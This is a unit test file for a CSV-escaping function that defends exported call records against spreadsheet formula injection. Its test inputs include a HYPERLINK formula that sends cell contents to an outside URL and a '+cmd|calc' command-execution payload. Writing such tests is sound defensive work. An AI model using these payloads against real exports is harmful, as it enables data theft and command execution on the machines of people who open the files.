import { describe, expect, it } from "vitest";

import { csvEscape } from "@/lib/calls/csv";

describe("csvEscape", () => {
  it("turns a caller name that is a formula into plain text", () => {
    expect(csvEscape('=HYPERLINK("http://site/?"&C2,"Click")')).toBe(
      `"'=HYPERLINK(""http://site/?""&C2,""Click"")"`,
    );
    for (const value of ["=1+1", "@SUM(A1)", "+cmd|calc", "-2+3+cmd", "\t=1"]) {
      expect(csvEscape(value)).toBe(`'${value}`);
    }
    expect(csvEscape("\r=1")).toBe(`"'\r=1"`);
  });

  it("leaves phone numbers and ordinary names alone", () => {
    for (const value of ["+17045550100", "+1 (704) 555-0100", "(704) 555-0100", "Jordan O'Neil", "no-answer", ""]) {
      expect(csvEscape(value)).toBe(value);
    }
  });

  it("still quotes commas and quote marks", () => {
    expect(csvEscape('Smith, "Al"')).toBe('"Smith, ""Al"""');
  });
});
